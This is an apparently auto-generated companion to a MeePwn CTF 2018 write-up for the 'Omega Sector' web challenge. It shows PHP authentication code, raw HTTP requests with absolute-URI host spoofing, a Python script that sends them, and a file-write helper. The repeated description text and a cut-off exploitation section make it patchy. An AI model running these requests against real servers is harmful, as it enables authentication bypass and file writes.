# Omega Sector (web, 44 solved, 140p)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-17BC4A7305E5E9CA`
> Repository: p4-team/ctf
> Original path: 2018-07-13-meepwn-ctf/web_omega/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-13-meepwn-ctf/web_omega/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** 2018 07 13 Meepwn CTF
**Difficulty:** 

## Description

For starters we get php source code by finding hint in the html about is_debug=1 parameter. The important part is: After we pass this check we can authenticate. The tricky part is that normally REQUEST_URI contains only the file path, not the hostname. And if there is no hostname there, then we get into the condition and overwrite the $remote with our own IP. But if we go to https://secure.php.net/manual/pl/reserved.variables.server.php and read a bit we can find: Basically we can send request: And it will pass the check just fine. We can do the same for alien and therefore get session cookies authenticated to access omega_sector.php and alien_sector.php. We can automate this with:

## Concept

For starters we get php source code by finding hint in the html about is_debug=1 parameter. The important part is: After we pass this check we can authenticate. The tricky part is that normally REQUEST_URI contains only the file path, not the hostname. And if there is no hostname there, then we get into the condition and overwrite the $remote with our own IP. But if we go to https://secure.php.net/manual/pl/reserved.variables.server.php and read a bit we can find: Basically we can send request: And it will pass the check just fine. We can do the same for alien and therefore get session cookies authenticated to access omega_sector.php and alien_sector.php. We can automate this with:

## Objective

Reproduce the documented solution for Omega Sector (web, 44 solved, 140p) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Authenticate
- Authenticate (command 2)
- Authenticate (command 3)
- Exploit

## Tools

netcat, python, file

## Phases

### analysis: Authenticate

For starters we get php source code by finding hint in the html about is_debug=1 parameter. The important part is: After we pass this check we can authenticate. The tricky part is that normally REQUEST_URI contains only the file path, not the hostname. And if there is no hostname there, then we get into the condition and overwrite the $remote with our own IP. But if we go to https://secure.php.net/manual/pl/reserved.variables.server.php and read a bit we can find: Basically we can send request:

```php
$remote=$_SERVER['REQUEST_URI'];

if(strpos(urldecode($remote),'..'))
{
mapl_die();
}

if(!parse_url($remote, PHP_URL_HOST))
{
    $remote='http://'.$_SERVER['REMOTE_ADDR'].$_SERVER['REQUEST_URI'];
}
$whoareyou=parse_url($remote, PHP_URL_HOST);

if($whoareyou==="alien.somewhere.meepwn.team"){
```

**Expected:** Note that $_SERVER['REQUEST_URI'] might include the scheme and domain in certain cases.

### analysis: Authenticate (command 2)

For starters we get php source code by finding hint in the html about is_debug=1 parameter. The important part is: After we pass this check we can authenticate. The tricky part is that normally REQUEST_URI contains only the file path, not the hostname. And if there is no hostname there, then we get into the condition and overwrite the $remote with our own IP. But if we go to https://secure.php.net/manual/pl/reserved.variables.server.php and read a bit we can find: Basically we can send request:

Documented artifact:
GET http://human.ludibrium.meepwn.team?human=Yes 
HTTP/1.0
Host: human.ludibrium.meepwn.team
Connection: close

**Expected:** Note that $_SERVER['REQUEST_URI'] might include the scheme and domain in certain cases.

### analysis: Authenticate (command 3)

For starters we get php source code by finding hint in the html about is_debug=1 parameter. The important part is: After we pass this check we can authenticate. The tricky part is that normally REQUEST_URI contains only the file path, not the hostname. And if there is no hostname there, then we get into the condition and overwrite the $remote with our own IP. But if we go to https://secure.php.net/manual/pl/reserved.variables.server.php and read a bit we can find: Basically we can send request:

```python
from crypto_commons.netcat.netcat_commons import nc
    s = nc("{target_ip}", 80)
    s.sendall("GET http://human.ludibrium.meepwn.team?human=Yes HTTP/1.0\r\nHost: human.ludibrium.meepwn.team\r\nConnection: close\r\n\r\n")
    print(s.recv(9999))

    s = nc("{target_ip}", 80)
    s.sendall("GET http://alien.somewhere.meepwn.team?alien=%40!%23%24%40!%40%40 HTTP/1.0\r\nHost: alien.somewhere.meepwn.team\r\nConnection: close\r\n\r\n")
    print(s.recv(9999))
```

**Expected:** Note that $_SERVER['REQUEST_URI'] might include the scheme and domain in certain cases.

### exploitation: Exploit

Once we get authenticated we can explore new parts of the system. Both look similar - there is a textbox where we can place some input and save it. Once we do this, we get the filepath to the resulting file, for example: Saved in human_message/239fe816a898ca6b036c5b21970af279.human And we can verify, the file is there. If we look at the POST request, we can see that we control 2 parameters -> message and type. Type is interesting because it is set to human here, and it seems there is no validati

```python
def send_alien(content, path):
    r = requests.post('http://{target_ip}/alien_sector.php', data={'message': content, 'type': path},
                      headers={'Cookie': 'PHPSESSID=a3bdqr9r40csph3el906dphtc0'})
    print(r.text)
```

**Expected:** showed us that basically human can use only letters, digits and whitespaces, and alien can use symbols and punctation.

## Source

- Repository: `p4-team/ctf`
- Path: `2018-07-13-meepwn-ctf/web_omega/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-13-meepwn-ctf/web_omega/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
